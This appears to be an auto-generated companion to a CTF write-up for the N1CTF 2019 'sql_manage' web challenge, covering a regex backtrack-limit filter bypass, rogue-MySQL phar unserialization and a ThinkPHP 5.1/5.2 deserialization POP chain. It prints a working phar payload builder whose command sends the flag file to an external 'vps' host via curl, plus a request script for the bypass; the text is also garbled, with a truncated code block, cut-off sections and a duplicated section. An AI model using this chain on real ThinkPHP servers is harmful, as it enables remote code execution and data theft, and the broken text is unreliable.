# EN writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F5A64600B5368F6C`
> Repository: Nu1LCTF/n1ctf-2019
> Original path: WEB/sql_manage/EN_writeup.md
> Source: https://github.com/Nu1LCTF/n1ctf-2019/blob/1e6876d34a3150e5a86d47447d7ce134001dd10e/WEB/sql_manage/EN_writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `deserialization`
**Platform:** N 1 CTF 2019
**Difficulty:** 

## Description

The idea of ​​this challenge comes fromTSec 2019 议题 PPT：Comprehensive analysis of the mysql client attack chain，But the core of the investigation is the tp5.2 deserialization vulnerability mining(Expected solution can be broken tp5.1.x and tp5.2.x).

## Concept

The first is the entry point think\process\pipes\windows file_exists can trigger toString method Global search toString method, follow upthink\model\concern\Conversion View its toJson method, Continue to follow up toArray method。 Let's take a look getAttr method. follow up getValue，The vulnerability is here. We go back in time$closure，$value，$this->data $closure = $this->withAttr[$fieldName];，We can control$this->withAttr $fieldName = $this->getRealFieldName($name); follow upgetRealFieldName $strict default is true，so the incoming string will be returned as is. Incoming is $name，Also a parameter $key of getAttr，It is also the key name of $data. $data is the result of the combination of $this

## Objective

Reproduce the documented solution for EN writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- regular expression back track
- Mysql Phar Unserialize
- Tp5.1.x - 5.2.x deserialization POP chain analysis
- sql_manage

## Tools

curl, netcat, python, file

## Phases

### analysis: regular expression back track

This point @PHITHON in codebreaking has been out of the problem. https://www.leavesongs.com/PENETRATION/use-pcre-backtrack-limit-to-bypass-restrict.html

```php
if(preg_match('/sleep|BENCHMARK|processlist|GET_LOCK|information_schema|into.+?outfile|into.+?dumpfile|\/\*.*\*\//is', $query)) {
    die('Go out!!!');
}
```

### analysis: Mysql Phar Unserialize

A long time ago, @zsx in the articlePhar与Stream Wrapper造成PHP RCE的深入挖掘that LOCAL mysql could trigger Phar Unserialize There is a mention of the local limitations of these two configurations. Which is actually the reason that usingRogue Mysql Servercan only read files in /tmp. In addition, the mysql user needs to have insert permissions, otherwise an error will be reported. Therefore, it is not possible to directly execute LOAD DATA LOCAL INFILE in the challenge to trigger phar unserialize. @LoRex

**Expected:** [mysqld]
local-infile=1
secure_file_priv=""

### analysis: Tp5.1.x - 5.2.x deserialization POP chain analysis

The first is the entry point think\process\pipes\windows file_exists can trigger toString method Global search toString method, follow upthink\model\concern\Conversion View its toJson method, Continue to follow up toArray method。 Let's take a look getAttr method. follow up getValue，The vulnerability is here. We go back in time$closure，$value，$this->data $closure = $this->withAttr[$fieldName];，We can control$this->withAttr $fieldName = $this->getRealFieldName($name); follow upgetRealFieldName $st

```php
files = array($files);
        }
    }
}

namespace think\model\concern {
    trait Conversion
    {
        protected $append = array("Smi1e" => "1");
    }

    trait Attribute
    {
        private $data;
        private $withAttr = array("Smi1e" => "system");

        public function get($system)
        {
            $this->data = array("Smi1e" => "$system");
        }
    }
}
namespace think {
    abstract class Model
    {
        use model\concern\Attribute;
        use model\concern\Conversion;
    }
}

namespace think\model{
    use think\Model;
    class Pivot extends Model
    {
        public function __construct($system)
        {
            $this->get($system);
        }
    }
}

namespace {
    $Conver = new think\model\Pivot("curl http://vps/ -d '`tac /flag`';");
    $payload = new think\process\pipes\Windows($Conver);
    @unlink("phar.phar");
    $phar = new Phar("phar.phar"); //后缀名必须为phar
    $phar->startBuffering();
    $phar->setStub("GIF89a"); //设置stub
    $phar->setMetadata($payload); //将自定义的meta-data存入manifest
    $phar->addFromString("test.txt", "test"); //添加要压缩的文件
    //签名自动计算
    $phar->stopBuffering();
    echo urlencode(serialize($payload));
}
?>
```

**Expected:** returned as is.

### analysis: sql_manage

First find the mysql username and password in the source configuration file. View writable directory Construct a phar file and use regular expression back track to bypass the limit write file load_file can see that the write is successful. Use this project https://github.com/Gifts/Rogue-MySql-Server Change the file name to phar format The host is changed to the Rogue-MySql-Server host, and the username and password are free. The server nc, then execute any sql statement to trigger the phar unser

```php
if(preg_match('/sleep|BENCHMARK|processlist|GET_LOCK|information_schema|into.+?outfile|into.+?dumpfile|\/\*.*\*\//is', $query)) {
        die('Go out!!!');
 }
```

### analysis: sql_manage (command 2)

First find the mysql username and password in the source configuration file. View writable directory Construct a phar file and use regular expression back track to bypass the limit write file load_file can see that the write is successful. Use this project https://github.com/Gifts/Rogue-MySql-Server Change the file name to phar format The host is changed to the Rogue-MySql-Server host, and the username and password are free. The server nc, then execute any sql statement to trigger the phar unser

```python
#coding=utf-8
import requests
url = "http://{target_ip}:8001/query"
a = 'a'*1000000
data = {
    "query": "select 0x123456 into/*{}*/dumpfile '/tmp/smi1e123.phar';".format(a),
    "code": "nuk9"
}
cookie = {
    "PHPSESSID":"ik01ngjcquttltalvf7vk6aqap"
}

print(requests.post(url=url,data=data,cookies=cookie).text)
```

## Source

- Repository: `Nu1LCTF/n1ctf-2019`
- Path: `WEB/sql_manage/EN_writeup.md`
- Commit: `1e6876d34a3150e5a86d47447d7ce134001dd10e`
- URL: https://github.com/Nu1LCTF/n1ctf-2019/blob/1e6876d34a3150e5a86d47447d7ce134001dd10e/WEB/sql_manage/EN_writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
